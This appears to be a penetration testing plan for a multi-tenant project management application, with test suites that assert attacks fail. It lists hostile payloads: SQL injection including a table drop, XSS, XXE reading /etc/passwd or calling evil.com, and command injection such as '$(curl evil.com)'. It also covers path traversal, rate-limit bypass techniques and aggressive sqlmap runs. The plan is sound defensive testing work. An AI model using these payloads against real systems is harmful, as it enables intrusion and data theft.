# Penetration Testing Plan - OLGulve Project Manager

## Executive Summary

This document outlines a comprehensive penetration testing strategy for the OLGulve Project Manager application, covering authentication, authorization, multi-tenant isolation, GDPR compliance, and API security.

---

## 1. TESTING SCOPE & OBJECTIVES

### 1.1 In-Scope Systems
- **Production Environment**: api.olgulve.no
- **Staging Environment**: staging-api.olgulve.no
- **Web Application**: app.olgulve.no
- **Mobile APIs**: mobile-api.olgulve.no
- **AI Services**: ai.olgulve.no
- **MinIO Storage**: storage.olgulve.no
- **WebSocket Services**: ws.olgulve.no

### 1.2 Testing Objectives
1. Validate multi-tenant isolation boundaries
2. Test GDPR compliance mechanisms
3. Verify authentication and authorization controls
4. Assess API security and rate limiting
5. Evaluate data encryption implementation
6. Test input validation and output encoding
7. Verify secure session management
8. Assess third-party integration security

### 1.3 Out of Scope
- Physical security testing
- Social engineering (without prior approval)
- Denial of Service attacks on production
- Testing of third-party services (AWS, Auth0, etc.)

---

## 2. TESTING METHODOLOGY

### 2.1 Testing Phases

```mermaid
graph LR
    A[Reconnaissance] --> B[Scanning]
    B --> C[Enumeration]
    C --> D[Vulnerability Assessment]
    D --> E[Exploitation]
    E --> F[Post-Exploitation]
    F --> G[Reporting]
```

### 2.2 Testing Standards
- **OWASP Testing Guide v4.2**
- **OWASP API Security Top 10 2023**
- **PTES (Penetration Testing Execution Standard)**
- **NIST SP 800-115**
- **ISO 27001/27002**

---

## 3. DETAILED TEST CASES

### 3.1 Authentication Testing

#### TEST-AUTH-001: JWT Token Security
```typescript
describe('JWT Token Security', () => {
  test('Verify RS256 algorithm enforcement', async () => {
    // Attempt to use HS256 with public key as secret
    const maliciousToken = jwt.sign(payload, publicKey, { algorithm: 'HS256' });
    const response = await api.get('/protected', {
      headers: { Authorization: `Bearer ${maliciousToken}` }
    });
    expect(response.status).toBe(401);
  });

  test('Test token expiration enforcement', async () => {
    const expiredToken = generateExpiredToken();
    const response = await api.get('/protected', {
      headers: { Authorization: `Bearer ${expiredToken}` }
    });
    expect(response.status).toBe(401);
  });

  test('Verify JTI blacklisting after logout', async () => {
    const token = await login();
    await logout(token);
    const response = await api.get('/protected', {
      headers: { Authorization: `Bearer ${token}` }
    });
    expect(response.status).toBe(401);
  });
});
```

#### TEST-AUTH-002: Multi-Factor Authentication
```typescript
test('MFA bypass attempts', async () => {
  // Attempt direct access to MFA-protected endpoints
  const tests = [
    { method: 'parameter_pollution', payload: { mfa_verified: true } },
    { method: 'race_condition', concurrent: 10 },
    { method: 'session_fixation', sessionId: 'fixed-session-id' },
    { method: 'token_reuse', reuseOldToken: true }
  ];
  
  for (const test of tests) {
    const result = await attemptMFABypass(test);
    expect(result.bypassed).toBe(false);
  }
});
```

#### TEST-AUTH-003: Password Security
```bash
# Test password policy enforcement
curl -X POST https://api.olgulve.no/auth/register \
  -H "Content-Type: application/json" \
  -d '{
    "email": "test@example.com",
    "password": "weak"
  }'
# Expected: 400 Bad Request - Password does not meet requirements

# Test password reset token security
# 1. Request reset
# 2. Attempt to use token multiple times
# 3. Test token expiration
# 4. Test token entropy
```

### 3.2 Multi-Tenant Isolation Testing

#### TEST-TENANT-001: Cross-Tenant Data Access
```typescript
describe('Tenant Isolation', () => {
  test('Prevent cross-tenant data access via direct ID', async () => {
    const tenantA = await createTenant('A');
    const tenantB = await createTenant('B');
    const projectA = await createProject(tenantA);
    
    // Attempt to access Tenant A's project as Tenant B
    const response = await api.get(`/projects/${projectA.id}`, {
      headers: { 'X-Tenant-ID': tenantB.id }
    });
    
    expect(response.status).toBe(404); // Should not be found
  });

  test('SQL injection attempting tenant bypass', async () => {
    const payloads = [
      "' OR tenant_id IS NOT NULL--",
      "'; UPDATE projects SET tenant_id='attacker-tenant'--",
      "' UNION SELECT * FROM projects--",
      "${normalId} OR 1=1"
    ];
    
    for (const payload of payloads) {
      const response = await api.get(`/projects/${payload}`);
      expect(response.status).not.toBe(200);
    }
  });

  test('GraphQL query depth attack for tenant data', async () => {
    const deepQuery = `
      query {
        tenant {
          projects {
            documents {
              rooms {
                specifications {
                  items {
                    pricebook {
                      tenant {
                        # Attempt to traverse to other tenants
                        id
                        name
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
    `;
    
    const response = await graphql(deepQuery);
    expect(response.errors).toBeDefined();
  });
});
```

#### TEST-TENANT-002: Resource Quota Bypass
```typescript
test('Attempt to exceed tenant quotas', async () => {
  const tenant = await createLimitedTenant({ maxProjects: 10 });
  
  // Create maximum allowed projects
  for (let i = 0; i < 10; i++) {
    await createProject(tenant);
  }
  
  // Attempt to create one more
  const response = await api.post('/projects', projectData, {
    headers: { 'X-Tenant-ID': tenant.id }
  });
  
  expect(response.status).toBe(429); // Quota exceeded
  expect(response.data.error).toContain('quota');
});
```

### 3.3 API Security Testing

#### TEST-API-001: Rate Limiting Bypass
```python
import asyncio
import aiohttp

async def test_rate_limit_bypass():
    """Test various rate limiting bypass techniques"""
    
    # Technique 1: IP Rotation
    proxies = load_proxy_list()
    tasks = []
    for proxy in proxies[:100]:
        tasks.append(make_request(proxy))
    results = await asyncio.gather(*tasks)
    assert sum(r.status == 200 for r in results) < 50  # Should be rate limited
    
    # Technique 2: Header Manipulation
    headers_variations = [
        {'X-Forwarded-For': f'192.168.1.{i}'},
        {'X-Real-IP': f'10.0.0.{i}'},
        {'X-Originating-IP': f'172.16.0.{i}'},
        {'CF-Connecting-IP': f'1.1.1.{i}'}
    ]
    
    # Technique 3: Case Variation
    endpoints = [
        '/api/users',
        '/API/users',
        '/Api/Users',
        '/api/USERS'
    ]
    
    # Technique 4: Race Condition
    async def race_condition_test():
        async with aiohttp.ClientSession() as session:
            tasks = [session.get(url) for _ in range(1000)]
            responses = await asyncio.gather(*tasks)
            successful = sum(1 for r in responses if r.status == 200)
            return successful
    
    race_results = await race_condition_test()
    assert race_results < 100  # Should enforce rate limit
```

#### TEST-API-002: Input Validation
```javascript
const injectionPayloads = {
  sql: [
    "'; DROP TABLE users--",
    "1' OR '1'='1",
    "admin'--",
    "' UNION SELECT * FROM users--"
  ],
  nosql: [
    '{"$ne": null}',
    '{"$gt": ""}',
    '{"$regex": ".*"}',
    '{"password": {"$ne": 1}}'
  ],
  xss: [
    '<script>alert(1)</script>',
    '<img src=x onerror=alert(1)>',
    'javascript:alert(1)',
    '<svg onload=alert(1)>'
  ],
  xxe: [
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
    '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://evil.com/xxe">]>'
  ],
  command: [
    '| ls -la',
    '; cat /etc/passwd',
    '`whoami`',
    '$(curl evil.com)'
  ],
  path: [
    '../../../etc/passwd',
    '..\\..\\..\\windows\\system32\\config\\sam',
    'file:///etc/passwd',
    '....//....//....//etc/passwd'
  ],
  ldap: [
    '*)(uid=*',
    '*)(|(uid=*',
    'admin)(|(password=*',
    '*))%00'
  ],
  ssti: [
    '{{7*7}}',
    '${7*7}',
    '<%= 7*7 %>',
    '#{7*7}'
  ]
};

async function testInjections(endpoint, payloads) {
  for (const [type, vectors] of Object.entries(payloads)) {
    for (const payload of vectors) {
      const response = await fetch(endpoint, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ data: payload })
      });
      
      // Check for successful injection indicators
      const body = await response.text();
      assert(!body.includes('root:'), `${type} injection successful`);
      assert(!body.includes('SELECT'), `${type} injection successful`);
      assert(response.status !== 500, `Server error on ${type} payload`);
    }
  }
}
```

### 3.4 GDPR Compliance Testing

#### TEST-GDPR-001: Data Subject Rights
```typescript
describe('GDPR Data Subject Rights', () => {
  test('Data export completeness', async () => {
    const userId = await createUser();
    await generateUserActivity(userId);
    
    const exportData = await api.get(`/gdpr/export/${userId}`);
    
    // Verify all data categories are included
    expect(exportData).toHaveProperty('personalData');
    expect(exportData).toHaveProperty('activityLogs');
    expect(exportData).toHaveProperty('consentRecords');
    expect(exportData).toHaveProperty('processingPurposes');
    expect(exportData).toHaveProperty('thirdPartySharing');
  });

  test('Right to erasure implementation', async () => {
    const userId = await createUser();
    
    // Request deletion
    await api.delete(`/gdpr/erase/${userId}`);
    
    // Verify data is actually deleted/anonymized
    const userData = await directDatabaseQuery(`SELECT * FROM users WHERE id = '${userId}'`);
    expect(userData).toBeNull();
    
    // Check cascading deletion
    const relatedData = await directDatabaseQuery(`
      SELECT * FROM projects WHERE user_id = '${userId}'
      UNION SELECT * FROM documents WHERE user_id = '${userId}'
    `);
    expect(relatedData.length).toBe(0);
  });

  test('Consent withdrawal effectiveness', async () => {
    const userId = await createUser();
    
    // Grant consent
    await api.post('/gdpr/consent', {
      userId,
      type: 'marketing',
      granted: true
    });
    
    // Withdraw consent
    await api.delete(`/gdpr/consent/${userId}/marketing`);
    
    // Attempt to send marketing email
    const marketingResult = await sendMarketingEmail(userId);
    expect(marketingResult.blocked).toBe(true);
    expect(marketingResult.reason).toContain('consent');
  });
});
```

### 3.5 Session Management Testing

#### TEST-SESSION-001: Session Security
```python
def test_session_fixation():
    """Test session fixation vulnerability"""
    # Get a session before authentication
    session1 = requests.Session()
    resp1 = session1.get('https://app.olgulve.no')
    session_id_before = session1.cookies.get('session_id')
    
    # Login
    session1.post('https://app.olgulve.no/login', data={
        'username': 'testuser',
        'password': 'testpass'
    })
    
    # Check if session ID changed after login
    session_id_after = session1.cookies.get('session_id')
    assert session_id_before != session_id_after, "Session fixation vulnerability"

def test_session_hijacking():
    """Test session hijacking prevention"""
    # Login and get session
    session1 = login_user('user1')
    session_token = session1.cookies.get('session_id')
    
    # Try to use session from different IP
    session2 = requests.Session()
    session2.cookies.set('session_id', session_token)
    session2.headers['X-Forwarded-For'] = '192.168.1.100'
    
    resp = session2.get('https://app.olgulve.no/profile')
    assert resp.status_code == 401, "Session hijacking possible"
```

### 3.6 Encryption Testing

#### TEST-CRYPTO-001: Encryption Implementation
```bash
# Test SSL/TLS configuration
testssl.sh https://api.olgulve.no

# Check for weak ciphers
nmap --script ssl-enum-ciphers -p 443 api.olgulve.no

# Test HSTS implementation
curl -I https://api.olgulve.no | grep -i strict-transport-security

# Test certificate pinning
openssl s_client -connect api.olgulve.no:443 -servername api.olgulve.no
```

```typescript
test('Field-level encryption', async () => {
  // Insert sensitive data
  const sensitiveData = {
    ssn: '123-45-6789',
    creditCard: '4111111111111111',
    medicalRecord: 'Confidential medical information'
  };
  
  await api.post('/users/sensitive', sensitiveData);
  
  // Direct database query to check encryption
  const dbData = await directDatabaseQuery('SELECT * FROM user_sensitive_data');
  
  // Verify data is encrypted in database
  expect(dbData.ssn).not.toBe(sensitiveData.ssn);
  expect(dbData.creditCard).not.toBe(sensitiveData.creditCard);
  expect(dbData.medicalRecord).not.toBe(sensitiveData.medicalRecord);
  
  // Verify data can be decrypted properly
  const apiData = await api.get('/users/sensitive');
  expect(apiData.ssn).toBe(sensitiveData.ssn);
});
```

---

## 4. AUTOMATED SECURITY TESTING

### 4.1 CI/CD Integration
```yaml
# .github/workflows/security.yml
name: Security Testing Pipeline

on:
  push:
    branches: [main, develop]
  pull_request:
    branches: [main]
  schedule:
    - cron: '0 2 * * *'  # Daily at 2 AM

jobs:
  sast:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v2
      
      - name: Run Semgrep
        uses: returntocorp/semgrep-action@v1
        with:
          config: >-
            p/security-audit
            p/owasp-top-ten
            p/typescript
            
      - name: Run CodeQL
        uses: github/codeql-action/analyze@v2
        
      - name: Run Snyk
        uses: snyk/actions/node@master
        env:
          SNYK_TOKEN: ${{ secrets.SNYK_TOKEN }}

  dast:
    runs-on: ubuntu-latest
    steps:
      - name: OWASP ZAP Scan
        uses: zaproxy/action-full-scan@v0.3.0
        with:
          target: 'https://staging-api.olgulve.no'
          
      - name: Nuclei Scanner
        uses: projectdiscovery/nuclei-action@main
        with:
          target: 'https://staging-api.olgulve.no'
          
      - name: SQLMap Test
        run: |
          sqlmap -u "https://staging-api.olgulve.no/api/projects?id=1" \
            --batch --random-agent --level=5 --risk=3

  dependency-check:
    runs-on: ubuntu-latest
    steps:
      - name: NPM Audit
        run: npm audit --audit-level=moderate
        
      - name: OWASP Dependency Check
        uses: dependency-check/Dependency-Check_Action@main
        with:
          path: '.'
          format: 'HTML'
```

### 4.2 Security Test Suite
```typescript
// security.test.ts
import { SecurityTester } from './lib/security-tester';

const tester = new SecurityTester({
  baseUrl: process.env.API_URL,
  verbose: true
});

describe('Automated Security Tests', () => {
  beforeAll(async () => {
    await tester.initialize();
  });

  test('OWASP Top 10 - Injection', async () => {
    const results = await tester.testInjections();
    expect(results.vulnerabilities).toHaveLength(0);
  });

  test('OWASP Top 10 - Broken Authentication', async () => {
    const results = await tester.testAuthentication();
    expect(results.vulnerabilities).toHaveLength(0);
  });

  test('OWASP Top 10 - Sensitive Data Exposure', async () => {
    const results = await tester.testDataExposure();
    expect(results.vulnerabilities).toHaveLength(0);
  });

  test('OWASP Top 10 - XXE', async () => {
    const results = await tester.testXXE();
    expect(results.vulnerabilities).toHaveLength(0);
  });

  test('OWASP Top 10 - Broken Access Control', async () => {
    const results = await tester.testAccessControl();
    expect(results.vulnerabilities).toHaveLength(0);
  });

  test('OWASP Top 10 - Security Misconfiguration', async () => {
    const results = await tester.testMisconfiguration();
    expect(results.vulnerabilities).toHaveLength(0);
  });

  test('OWASP Top 10 - XSS', async () => {
    const results = await tester.testXSS();
    expect(results.vulnerabilities).toHaveLength(0);
  });

  test('OWASP Top 10 - Insecure Deserialization', async () => {
    const results = await tester.testDeserialization();
    expect(results.vulnerabilities).toHaveLength(0);
  });

  test('OWASP Top 10 - Using Components with Known Vulnerabilities', async () => {
    const results = await tester.testDependencies();
    expect(results.vulnerabilities).toHaveLength(0);
  });

  test('OWASP Top 10 - Insufficient Logging & Monitoring', async () => {
    const results = await tester.testLogging();
    expect(results.vulnerabilities).toHaveLength(0);
  });
});
```

---

## 5. TESTING TOOLS & RESOURCES

### 5.1 Required Tools

#### Web Application Testing
- **Burp Suite Professional** - Comprehensive web testing
- **OWASP ZAP** - Open source web scanner
- **SQLMap** - SQL injection testing
- **Nikto** - Web server scanner
- **Dirb/Dirbuster** - Directory enumeration
- **WPScan** - WordPress scanning (if applicable)

#### API Testing
- **Postman** - API testing and automation
- **Newman** - CLI for Postman
- **SoapUI** - SOAP/REST testing
- **Insomnia** - REST/GraphQL client
- **GraphQL Voyager** - GraphQL introspection

#### Network Testing
- **Nmap** - Network discovery and security auditing
- **Wireshark** - Network protocol analyzer
- **Metasploit** - Exploitation framework
- **Nessus** - Vulnerability scanner
- **OpenVAS** - Open source vulnerability scanner

#### Source Code Analysis
- **Semgrep** - Static analysis
- **SonarQube** - Code quality and security
- **Snyk** - Dependency scanning
- **GitLeaks** - Secret scanning
- **TruffleHog** - Git history secret scanning

### 5.2 Custom Scripts
```python
# multi_tenant_fuzzer.py
import requests
import itertools

class MultiTenantFuzzer:
    def __init__(self, base_url, tenants):
        self.base_url = base_url
        self.tenants = tenants
        
    def fuzz_tenant_boundaries(self):
        """Test all permutations of tenant access"""
        for tenant_a, tenant_b in itertools.permutations(self.tenants, 2):
            # Get resources from tenant A
            resources = self.get_tenant_resources(tenant_a)
            
            # Try to access with tenant B's credentials
            for resource in resources:
                result = self.cross_tenant_access(tenant_b, resource)
                if result.status_code == 200:
                    print(f"VULNERABILITY: Tenant {tenant_b} accessed {tenant_a}'s resource {resource}")
                    
    def test_tenant_exhaustion(self, tenant):
        """Attempt to exhaust tenant resources"""
        while True:
            resp = self.create_resource(tenant)
            if resp.status_code != 201:
                print(f"Tenant {tenant} quota reached at {self.resource_count}")
                break
            self.resource_count += 1
```

---

## 6. REPORTING TEMPLATE

### 6.1 Vulnerability Report Format

```markdown
## Vulnerability ID: VULN-2024-001

### Title
SQL Injection in Project Search API

### Severity
**Critical** (CVSS 3.1: 9.8)

### Description
The `/api/projects/search` endpoint is vulnerable to SQL injection through the `name` parameter.

### Impact
- Complete database access
- Data exfiltration
- Data modification
- Potential RCE through xp_cmdshell

### Proof of Concept
```bash
curl -X GET "https://api.olgulve.no/api/projects/search?name=test'%20OR%201=1--"
```

### Affected Components
- API Version: 2.1.0
- Endpoint: `/api/projects/search`
- Parameter: `name`
- File: `src/routes/projects.ts:142`

### Remediation
1. Use parameterized queries
2. Implement input validation
3. Apply principle of least privilege to database user

### References
- CWE-89: SQL Injection
- OWASP: SQL Injection Prevention Cheat Sheet
```

### 6.2 Executive Summary Template

```markdown
# Penetration Testing Executive Summary

## Testing Period
January 15-22, 2024

## Overall Risk Rating
**MEDIUM-HIGH**

## Key Findings
1. **2 Critical** vulnerabilities requiring immediate attention
2. **5 High** severity issues to be addressed within 30 days
3. **12 Medium** severity findings for next release cycle
4. **8 Low** severity issues for future consideration

## Positive Findings
- Strong encryption implementation
- Effective rate limiting on most endpoints
- Comprehensive audit logging
- GDPR compliance mechanisms working as designed

## Priority Recommendations
1. Patch SQL injection vulnerabilities immediately
2. Strengthen tenant isolation boundaries
3. Implement additional MFA bypass protections
4. Enhance input validation across all endpoints

## Compliance Status
- PCI DSS: 85% compliant
- GDPR: 92% compliant
- ISO 27001: 78% compliant
```

---

## 7. REMEDIATION TRACKING

### 7.1 Vulnerability Management Process

| Phase | Timeline | Responsibility | Actions |
|-------|----------|---------------|---------|
| Discovery | T+0 | Security Team | Document and classify vulnerability |
| Triage | T+2 hours | Security + Dev | Assess impact and priority |
| Assignment | T+4 hours | Dev Manager | Assign to developer |
| Development | T+X days | Developer | Create and test fix |
| Review | T+1 day | Security Team | Verify remediation |
| Deployment | T+1 day | DevOps | Deploy to production |
| Verification | T+1 day | Security Team | Retest vulnerability |
| Closure | T+1 day | Security Team | Update documentation |

### 7.2 SLA by Severity

| Severity | CVSS Score | Remediation SLA | Notification Required |
|----------|------------|-----------------|----------------------|
| Critical | 9.0-10.0 | 24 hours | Immediate - All stakeholders |
| High | 7.0-8.9 | 7 days | Within 24 hours - Management |
| Medium | 4.0-6.9 | 30 days | Weekly report |
| Low | 0.1-3.9 | 90 days | Monthly report |

---

## 8. CONTINUOUS SECURITY TESTING

### 8.1 Testing Schedule

| Test Type | Frequency | Scope | Duration |
|-----------|-----------|-------|----------|
| Automated SAST | Every commit | Full codebase | 10-15 min |
| Dependency Scan | Daily | All dependencies | 5-10 min |
| DAST Scan | Weekly | Staging environment | 2-4 hours |
| Manual Penetration Test | Quarterly | Full application | 5 days |
| Red Team Exercise | Annually | Full infrastructure | 10 days |
| Compliance Audit | Bi-annually | GDPR, PCI DSS | 3 days |

### 8.2 Security Metrics & KPIs

```yaml
Security KPIs:
  - Mean Time to Detect (MTTD): < 1 hour
  - Mean Time to Respond (MTTR): < 4 hours  
  - Vulnerability Escape Rate: < 5%
  - Security Test Coverage: > 90%
  - Critical Vulnerability SLA Compliance: 100%
  - Security Training Completion: > 95%
  - Secure Code Review Coverage: 100% for critical functions
  - Third-party Security Assessment: All vendors annually
```

---

## 9. APPENDICES

### Appendix A: Testing Checklist

- [ ] Pre-engagement authorization obtained
- [ ] Testing environment prepared
- [ ] Backup and rollback procedures confirmed
- [ ] Communication channels established
- [ ] Testing window scheduled
- [ ] Whitelisting of testing IPs completed
- [ ] Emergency contacts documented
- [ ] Legal and compliance review completed

### Appendix B: Emergency Procedures

In case of:
1. **Production impact**: Immediately stop testing, contact DevOps
2. **Data breach discovery**: Follow incident response plan
3. **System crash**: Initiate recovery procedures
4. **Accidental data modification**: Restore from backup

### Appendix C: Contact Information

| Role | Name | Email | Phone | Availability |
|------|------|-------|-------|-------------|
| Security Lead | | | | 24/7 |
| DevOps Lead | | | | 24/7 |
| Development Lead | | | | Business hours |
| DPO | | | | Business hours |
| Executive Sponsor | | | | Business hours |

---

## APPROVAL & SIGN-OFF

| Role | Name | Signature | Date |
|------|------|-----------|------|
| Chief Information Security Officer | | | |
| Chief Technology Officer | | | |
| Head of Development | | | |
| Data Protection Officer | | | |

---

*This penetration testing plan should be reviewed and updated quarterly to address evolving threats and changes to the application architecture.*